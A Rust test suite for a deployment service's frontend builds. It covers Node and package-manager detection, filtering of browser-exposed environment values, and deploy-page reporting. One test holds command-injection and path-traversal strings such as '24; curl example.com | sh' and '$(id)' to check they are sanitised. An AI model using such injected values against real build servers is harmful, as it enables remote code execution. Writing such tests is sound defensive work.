//! A build of an app with a frontend: what the server gets for it, and what its deploy shows.

use app::actions::{build_frontends, server_builds};
use app::models::{
    BuildCommands, BuildsOn, DeploymentStep, FoundFrontend, FrontendChoice, Release, ServerMetric, Site, SiteBuild,
    StepStatus, TeamRole, TroubleCode,
};
use app::services::jobs::Next;
use laravel::db::Json;
use laravel::model::{create, update};
use laravel::queue;
use laravel::testing::prelude::*;
use serde_json::Value;
use sokmo_engine::build::{BuildWork, Frontend, PackageManager};
use sokmo_engine::job::{JobRequest, JobWork};
use sokmo_engine::{FakeResponse, FakeRunner};
use sokmo_github::FakeHttpClient;

use crate::build_settings::someone;
use crate::server_builds::{
    FIRST, SECOND, answer, build_of, code, count, deploy_of, github, now, on_agent, props, queued, server_that_builds,
    shop, team,
};
use crate::support::FakeRemote;

pub const REACT: &str = r#"{"scripts":{"build":"vite build"},"dependencies":{"react":"^19.0"}}"#;

fn file(text: &str) -> Value {
    json!({ "__typename": "Blob", "text": text, "isTruncated": false })
}

/// What GitHub says about the frontend at one commit, in one answer.
pub fn holds(http: &FakeHttpClient, names: &[&str], package: Option<&str>, nvmrc: Option<&str>) {
    let entries: Vec<_> = names
        .iter()
        .map(|name| json!({ "name": name, "type": "blob" }))
        .collect();
    let top = json!({ "__typename": "Tree", "entries": entries });
    let repository = json!({ "p0": top, "p1": package.map(file), "p2": nvmrc.map(file), "p3": null });
    http.respond(200, json!({ "data": { "repository": repository } }).to_string());
}

pub fn agent(version: &str) -> (&'static str, FakeResponse) {
    let said = format!("sokmo-agent {version} protocol 1 configured");
    ("agent.version", FakeResponse::ok().stdout(said))
}

/// A server that takes a frontend, and answers `more` before anything else.
pub fn takes<const N: usize>(runner: &FakeRunner, more: [(&'static str, FakeResponse); N]) {
    now(runner, []);
    runner.forget_answers();
    for (key, response) in more.into_iter().chain([
        agent("0.19.0"),
        ("build.start", answer("running", "starting", json!({}))),
        ("build.status", answer("running", "getting_code", json!({}))),
        (
            "build.log",
            FakeResponse::ok().stdout(json!({ "next": 0, "more": false, "lines": [] }).to_string()),
        ),
    ]) {
        runner.on_key(key, response);
    }
}

pub fn sent(remote: &FakeRemote) -> (JobRequest, String) {
    let ran = remote.runner.history();
    let start = ran.iter().rev().find(|ran| ran.key == "build.start").unwrap();
    let text = String::from_utf8(start.stdin.clone().unwrap()).unwrap();
    (serde_json::from_str(&text).unwrap(), text)
}

pub fn work(request: &JobRequest) -> &BuildWork {
    match &request.work {
        JobWork::Build(work) => work,
        _ => panic!("not a build"),
    }
}

pub fn frontend(request: &JobRequest) -> &Frontend {
    work(request).frontend.as_ref().expect("a frontend")
}

pub async fn keys(build: &SiteBuild) -> laravel::Result<Vec<String>> {
    let steps = deploy_of(build).await?.steps().order_by(DeploymentStep::position);
    let steps = steps.filter(DeploymentStep::position.le(0)).get().await?;
    Ok(steps.into_iter().map(|step| step.key).collect())
}

#[laravel::test]
async fn the_server_gets_what_the_commit_asks_for(app: Application) -> laravel::Result<()> {
    let _queue = queue::fake();
    let (_, team) = team().await?;
    let site = shop(&team).await?;
    on_agent(site.server_id, "0.19.0").await?;
    let (hub, http) = github(&app);
    let remote = FakeRemote::new();
    takes(&remote.runner, []);
    let build = queued(&site, FIRST).await?;
    // Nobody has read the code yet.
    assert_eq!((keys(&build).await?.len(), build.memory_mib), (4, 600));

    code(&http);
    let package =
        r#"{"scripts":{"build":"vite build"},"packageManager":"pnpm@10.4.1+sha512.ab","engines":{"node":"20"}}"#;
    holds(
        &http,
        &["package.json", "pnpm-lock.yaml", ".nvmrc"],
        Some(package),
        Some("24\n"),
    );
    assert_eq!(server_builds::advance(&remote, &hub, build.id).await?, Next::Ask);
    let (request, _) = sent(&remote);
    let got = frontend(&request);
    assert_eq!((got.node.as_str(), got.manager), ("24", PackageManager::Pnpm));
    assert_eq!(got.manager_version.as_deref(), Some("10.4.1"));
    // The agent fills in the usual commands.
    assert_eq!((&got.install, &got.build), (&None, &None));
    assert_eq!(request.limits.memory_mib, 1024);
    assert_eq!(build_of(&site).await?.memory_mib, 1024);
    assert_eq!(
        keys(&build).await?,
        [
            "build_code",
            "build_packages",
            "build_prepare",
            "build_node",
            "build_frontend",
            "build_pack"
        ]
    );
    // It was read at the commit, and not at the branch.
    let asked = http.requests();
    let asked = asked.iter().find(|request| request.url.contains("graphql")).unwrap();
    assert!(String::from_utf8_lossy(asked.body.as_ref().unwrap()).contains(FIRST));

    // The next build knows it from the beginning.
    let saved = Site::find_or_fail(site.id).await?;
    assert!(build_frontends::has_one(&saved));
    Ok(())
}

#[laravel::test]
async fn an_app_without_a_frontend_sends_what_it_always_sent(app: Application) -> laravel::Result<()> {
    let _queue = queue::fake();
    let (_, team) = team().await?;
    let (hub, http) = github(&app);
    // No package.json, no build script, a monorepo, and no answer from GitHub.
    let monorepo = r#"{"workspaces":["apps/*"],"scripts":{"dev":"vite"}}"#;
    for package in [None, Some("{}"), Some(monorepo), Some("unread")] {
        let mut site = shop(&team).await?;
        update!(site {
            environment: "VITE_APP_NAME=Shop"
        })
        .await?;
        let remote = server_that_builds();
        let build = queued(&site, FIRST).await?;
        code(&http);
        match package {
            Some("unread") => http.respond(500, ""),
            Some(text) => {
                holds(&http, &["package.json", "package-lock.json"], Some(text), None);
                &http
            }
            None => {
                holds(&http, &["composer.json"], None, None);
                &http
            }
        };
        assert_eq!(server_builds::advance(&remote, &hub, build.id).await?, Next::Ask);
        let (request, text) = sent(&remote);
        assert!(work(&request).frontend.is_none());
        assert!(!text.contains("frontend") && !text.contains("VITE_"), "{text}");
        assert_eq!((request.limits.memory_mib, keys(&build).await?.len()), (600, 4));
        // An old agent takes it, and nobody asks for a newer one.
        assert_eq!(count(&remote, "agent.version"), 1);
        let known = Site::find_or_fail(site.id).await?.frontend_found;
        assert_eq!(known.is_none(), package == Some("unread"));
    }
    Ok(())
}

#[laravel::test]
async fn a_choice_wins_and_the_values_for_the_browser_go_along(app: Application) -> laravel::Result<()> {
    let _queue = queue::fake();
    let (_, team) = team().await?;
    let mut site = shop(&team).await?;
    on_agent(site.server_id, "0.19.0").await?;
    let environment = "APP_NAME=\"My Shop\"\nREVERB_APP_KEY=for-everybody\nDB_PASSWORD=only-the-app\n\
                       VITE_APP_NAME=\"${APP_NAME}\"\nVITE_REVERB_APP_KEY=\"${REVERB_APP_KEY}\"\n\
                       VITE_PRIVATE_TOKEN=nobody-reads-this\nvite_lower=1";
    update!(site {
        environment: environment,
        environment_config_keys: vec![
            "APP_NAME".to_owned(),
            "VITE_APP_NAME".to_owned(),
            "VITE_REVERB_APP_KEY".to_owned()
        ],
        build_commands: Some(BuildCommands {
            frontend: FrontendChoice {
                node: Some("22".to_owned()),
                manager: None,
                install: Some("npm install --legacy-peer-deps".to_owned()),
                build: Some("npm run build:shop".to_owned()),
            },
            ..BuildCommands::default()
        }),
    })
    .await?;
    let (hub, http) = github(&app);
    let remote = FakeRemote::new();
    takes(&remote.runner, []);
    let build = queued(&site, FIRST).await?;
    code(&http);
    holds(
        &http,
        &["package.json", "package-lock.json", ".nvmrc"],
        Some(REACT),
        Some("24"),
    );
    server_builds::advance(&remote, &hub, build.id).await?;
    let (request, text) = sent(&remote);
    let got = frontend(&request);
    assert_eq!((got.node.as_str(), got.manager), ("22", PackageManager::Npm));
    assert_eq!(got.install.as_deref(), Some("npm install --legacy-peer-deps"));
    assert_eq!(got.build.as_deref(), Some("npm run build:shop"));
    let values: Vec<_> = got
        .values
        .iter()
        .map(|(name, value)| (name.as_str(), value.as_str()))
        .collect();
    assert_eq!(
        values,
        [("VITE_APP_NAME", "My Shop"), ("VITE_REVERB_APP_KEY", "for-everybody")]
    );
    assert!(!text.contains("nobody-reads-this") && !text.contains("only-the-app"));
    // The log names what is not there, without its value.
    let steps = deploy_of(&build).await?.steps().get().await?;
    let log: String = steps.iter().map(|step| step.output.as_str()).collect();
    assert!(
        log.contains("VITE_PRIVATE_TOKEN") && !log.contains("nobody-reads"),
        "{log}"
    );
    Ok(())
}

#[laravel::test]
async fn a_version_from_a_stranger_never_reaches_the_server_as_it_is(app: Application) -> laravel::Result<()> {
    let _queue = queue::fake();
    let (_, team) = team().await?;
    let (hub, http) = github(&app);
    for (asked, node) in [
        ("24; curl example.com | sh", "26"),
        ("../../../etc/passwd", "26"),
        ("$(id)", "26"),
        ("999999999999999999999999", "26"),
        (">=22 <25", "24"),
        ("<=24", "24"),
        ("~24.11", "24.11.0"),
        (">=22.0.0 <22.1.0", "22.0.0"),
        (">=999", "999.0.0"),
        ("lts/jod", "22"),
        ("v24.11.1", "24.11.1"),
    ] {
        let site = shop(&team).await?;
        on_agent(site.server_id, "0.19.0").await?;
        let remote = FakeRemote::new();
        takes(&remote.runner, []);
        let build = queued(&site, FIRST).await?;
        code(&http);
        let package = json!({ "scripts": { "build": "x" }, "packageManager": "npm@$(id)" }).to_string();
        holds(&http, &["package.json", ".nvmrc"], Some(&package), Some(asked));
        assert_eq!(server_builds::advance(&remote, &hub, build.id).await?, Next::Ask);
        let (request, text) = sent(&remote);
        assert_eq!(frontend(&request).node, node, "{asked}");
        assert_eq!(frontend(&request).manager_version, None);
        assert!(!text.contains("$(id)") && !text.contains("curl"), "{text}");
        assert_eq!(request.validate(), Ok(()));
    }
    Ok(())
}

#[laravel::test]
async fn an_old_agent_is_asked_for_more_only_by_an_app_with_a_frontend(app: Application) -> laravel::Result<()> {
    let _queue = queue::fake();
    let (user, team) = team().await?;
    let site = shop(&team).await?;
    let (hub, http) = github(&app);
    // It answers 0.17.0, and nothing newer can be installed here.
    let remote = server_that_builds();
    let build = queued(&site, FIRST).await?;
    code(&http);
    holds(&http, &["package.json"], Some(REACT), None);
    assert_eq!(server_builds::advance(&remote, &hub, build.id).await?, Next::Over);
    assert_eq!(count(&remote, "build.start"), 0);
    let ended = build_of(&site).await?;
    let problem = ended.problem.as_ref().unwrap();
    assert_eq!(problem.code, TroubleCode::Server);
    assert!(
        !problem.text.contains(' ') || problem.text.contains("sokmo-agent"),
        "{}",
        problem.text
    );
    let deployment = deploy_of(&build).await?;
    let page = props(&app, &user, &format!("/deployments/{}", deployment.public_id)).await;
    assert_eq!(page["build"]["offer"]["kind"], "again");
    Ok(())
}

#[laravel::test]
async fn the_deploy_shows_both_steps_with_their_times_and_what_is_missing(app: Application) -> laravel::Result<()> {
    let _queue = queue::fake();
    let (user, team) = team().await?;
    let site = shop(&team).await?;
    on_agent(site.server_id, "0.19.0").await?;
    let (hub, http) = github(&app);
    let remote = FakeRemote::new();
    takes(&remote.runner, []);
    let build = queued(&site, FIRST).await?;
    code(&http);
    holds(&http, &["package.json"], Some(REACT), None);
    server_builds::advance(&remote, &hub, build.id).await?;

    let time = |step: &str, ms: u64| json!({ "step": step, "ms": ms });
    let done = [
        time("getting_code", 900),
        time("installing_packages", 4000),
        time("preparing_app", 800),
        time("installing_frontend", 21_000),
    ];
    let running = answer(
        "running",
        "building_frontend",
        json!({ "build": { "steps": done, "peak_mib": 700, "node": "26.1.0", "lock_file": "" } }),
    );
    takes(&remote.runner, [("build.status", running)]);
    server_builds::advance(&remote, &hub, build.id).await?;
    let step = async |key: &str| -> laravel::Result<DeploymentStep> {
        deploy_of(&build)
            .await?
            .steps()
            .filter(DeploymentStep::key.eq(key))
            .first_or_fail()
            .await
    };
    let node = step("build_node").await?;
    assert_eq!((node.status, node.duration_ms), (StepStatus::Ok, Some(21_000)));
    assert_eq!(step("build_frontend").await?.status, StepStatus::Running);
    assert_eq!(step("build_pack").await?.status, StepStatus::Pending);

    let all: Vec<_> = done
        .into_iter()
        .chain([time("building_frontend", 9000), time("packing_release", 500)])
        .collect();
    let report = json!({
        "steps": all, "peak_mib": 812, "node": "26.1.0", "lock_file": "",
        "release": { "sha256": "ab".repeat(32), "bytes": 5_000_000 }
    });
    let ended = answer("succeeded", "packing_release", json!({ "build": report }));
    takes(&remote.runner, [("build.status", ended)]);
    assert_eq!(server_builds::advance(&remote, &hub, build.id).await?, Next::Over);
    assert_eq!(step("build_frontend").await?.duration_ms, Some(9000));
    let told = step("build_node").await?.output;
    assert!(
        told.contains("Run npm install on your computer and push package-lock.json"),
        "{told}"
    );
    let page = props(&app, &user, &format!("/sites/{}/build", site.public_id)).await;
    assert_eq!(page["build"]["last"][0]["steps"]["build_node"], 21_000);
    Ok(())
}

#[laravel::test]
async fn a_problem_of_the_frontend_says_the_one_thing_to_do(app: Application) -> laravel::Result<()> {
    let _queue = queue::fake();
    let (user, team) = team().await?;
    let (hub, http) = github(&app);
    for (problem, code_of, says, offer) in [
        ("frontend_lock_mismatch", "lock", "push package-lock.json", Value::Null),
        ("node_version", "node", "Choose another one", Value::Null),
        ("node_source", "network", "nodejs.org", json!("again")),
        ("frontend_sign_in", "token", "GitHub Actions", json!("github")),
        (
            "frontend_packages_failed",
            "command",
            "The log says why",
            json!("again"),
        ),
        ("frontend_failed", "command", "The log says why", json!("again")),
        ("package_manager_failed", "command", "package.json", json!("again")),
        ("node_library", "node", "libatomic1", Value::Null),
        ("needs_node", "node", "Deploy again", json!("again")),
        ("memory_limit", "memory", "", json!("memory")),
    ] {
        let site = shop(&team).await?;
        on_agent(site.server_id, "0.19.0").await?;
        let remote = FakeRemote::new();
        takes(&remote.runner, []);
        let build = queued(&site, FIRST).await?;
        code(&http);
        holds(&http, &["package.json", "package-lock.json"], Some(REACT), None);
        server_builds::advance(&remote, &hub, build.id).await?;
        let ended =
            json!({ "problem": problem, "build": { "steps": [], "peak_mib": 1000, "lock_file": "package-lock.json" } });
        takes(
            &remote.runner,
            [("build.status", answer("failed", "installing_frontend", ended))],
        );
        assert_eq!(server_builds::advance(&remote, &hub, build.id).await?, Next::Over);
        let deployment = deploy_of(&build).await?;
        let page = props(&app, &user, &format!("/deployments/{}", deployment.public_id)).await;
        let told = &page["build"];
        assert_eq!(told["problem"]["code"], code_of, "{problem}: {told}");
        let text = told["problem"]["text"].as_str().unwrap();
        assert!(text.contains(says), "{problem}: {text}");
        assert_eq!(told["offer"]["kind"], offer, "{problem}: {told}");
        if problem == "memory_limit" {
            assert_eq!(told["offer"]["memory_mib"], 1536);
        }
    }
    Ok(())
}

/// A site can stop having a frontend, and a build that is there already follows its own commit.
#[laravel::test]
async fn each_build_follows_its_own_commit(app: Application) -> laravel::Result<()> {
    let _queue = queue::fake();
    let (_, team) = team().await?;
    let mut site = shop(&team).await?;
    on_agent(site.server_id, "0.19.0").await?;
    update!(site {
        frontend_found: Some(Json(FoundFrontend {
            builds: true,
            ..FoundFrontend::default()
        }))
    })
    .await?;
    let (hub, http) = github(&app);
    let remote = FakeRemote::new();
    takes(&remote.runner, []);
    let build = queued(&site, SECOND).await?;
    assert_eq!((keys(&build).await?.len(), build.memory_mib), (6, 1024));
    code(&http);
    holds(&http, &["composer.json"], None, None);
    server_builds::advance(&remote, &hub, build.id).await?;
    let (request, _) = sent(&remote);
    assert!(work(&request).frontend.is_none());
    assert_eq!((keys(&build).await?.len(), request.limits.memory_mib), (4, 600));
    // The steps of the deploy itself stay.
    let steps = deploy_of(&build).await?.steps().get().await?;
    assert!(steps.iter().any(|step| step.key == "switch"));
    Ok(())
}

/// The values for the browser are as old as the build that wrote them into the JavaScript.
#[laravel::test]
async fn the_environment_page_knows_who_builds_the_javascript(app: Application) -> laravel::Result<()> {
    let (user, team) = team().await?;
    let mut site = shop(&team).await?;
    let url = format!("/sites/{}/environment", site.public_id);
    assert_eq!(props(&app, &user, &url).await["site"]["builds_frontend"], false);
    update!(site {
        frontend_found: Some(Json(FoundFrontend {
            builds: true,
            ..FoundFrontend::default()
        }))
    })
    .await?;
    assert_eq!(props(&app, &user, &url).await["site"]["builds_frontend"], true);
    update!(site {
        builds_on: BuildsOn::Github
    })
    .await?;
    assert_eq!(props(&app, &user, &url).await["site"]["builds_frontend"], false);
    let deployer = someone(&team, TeamRole::Deployer).await?;
    let page = props(&app, &deployer, &url).await;
    assert_eq!(page["env_next_build"], json!([]));
    Ok(())
}

#[laravel::test]
async fn a_small_server_says_it_before_the_build(app: Application) -> laravel::Result<()> {
    let _queue = queue::fake();
    let (user, team) = team().await?;
    let mut site = shop(&team).await?;
    on_agent(site.server_id, "0.19.0").await?;
    let url = format!("/sites/{}/build", site.public_id);
    let mut read = create!(ServerMetric {
        server_id: site.server_id,
        mem_total_bytes: Some(957 * 1024 * 1024),
        mem_available_bytes: Some(400 * 1024 * 1024),
        captured_at: laravel::now(),
    })
    .await?;
    update!(site {
        frontend_found: Some(Json(FoundFrontend {
            builds: true,
            ..FoundFrontend::default()
        }))
    })
    .await?;
    let page = props(&app, &user, &url).await["build"].clone();
    let text = page["too_small"].as_str().unwrap();
    for part in [
        "needs 1 GB of memory",
        "has 1 GB in all",
        "GitHub Actions",
        "a server with 2 GB",
    ] {
        assert!(text.contains(part), "{text}");
    }
    assert_eq!(page["refusal"], Value::Null);
    update!(read {
        mem_total_bytes: Some(1967 * 1024 * 1024)
    })
    .await?;
    let page = props(&app, &user, &url).await["build"].clone();
    assert_eq!(page["too_small"], Value::Null);
    assert_eq!(page["memory"]["suggested_mib"], 1024);
    let release = Release::find_or_fail(site.current_release_id.unwrap()).await?;
    assert_eq!(build_frontends::made_at(release.id).await?, None);
    Ok(())
}

/// Automatic would ask for the same version again when a file names it.
#[laravel::test]
async fn a_version_that_does_not_exist_is_put_right_where_it_is_written(app: Application) -> laravel::Result<()> {
    let _queue = queue::fake();
    let (user, team) = team().await?;
    let (hub, http) = github(&app);
    for (nvmrc, chosen, file) in [
        (Some("24.99.0"), None, json!(".nvmrc")),
        (Some("24.99.0"), Some("24"), Value::Null),
        // The build took the newest one then.
        (Some("no version"), None, Value::Null),
        (None, None, Value::Null),
    ] {
        let mut site = shop(&team).await?;
        on_agent(site.server_id, "0.19.0").await?;
        update!(site {
            build_commands: Some(BuildCommands {
                frontend: FrontendChoice {
                    node: chosen.map(str::to_owned),
                    ..FrontendChoice::default()
                },
                ..BuildCommands::default()
            }),
        })
        .await?;
        let remote = FakeRemote::new();
        takes(&remote.runner, []);
        let build = queued(&site, FIRST).await?;
        code(&http);
        holds(&http, &["package.json"], Some(REACT), nvmrc);
        server_builds::advance(&remote, &hub, build.id).await?;
        let ended = answer("failed", "installing_frontend", json!({ "problem": "node_version" }));
        takes(&remote.runner, [("build.status", ended)]);
        assert_eq!(server_builds::advance(&remote, &hub, build.id).await?, Next::Over);
        let deployment = deploy_of(&build).await?;
        let page = props(&app, &user, &format!("/deployments/{}", deployment.public_id)).await;
        assert_eq!(page["build"]["problem"]["said"], "node_version");
        assert_eq!(page["build"].get("node_file"), Some(&file), "{nvmrc:?} {chosen:?}");
    }
    Ok(())
}
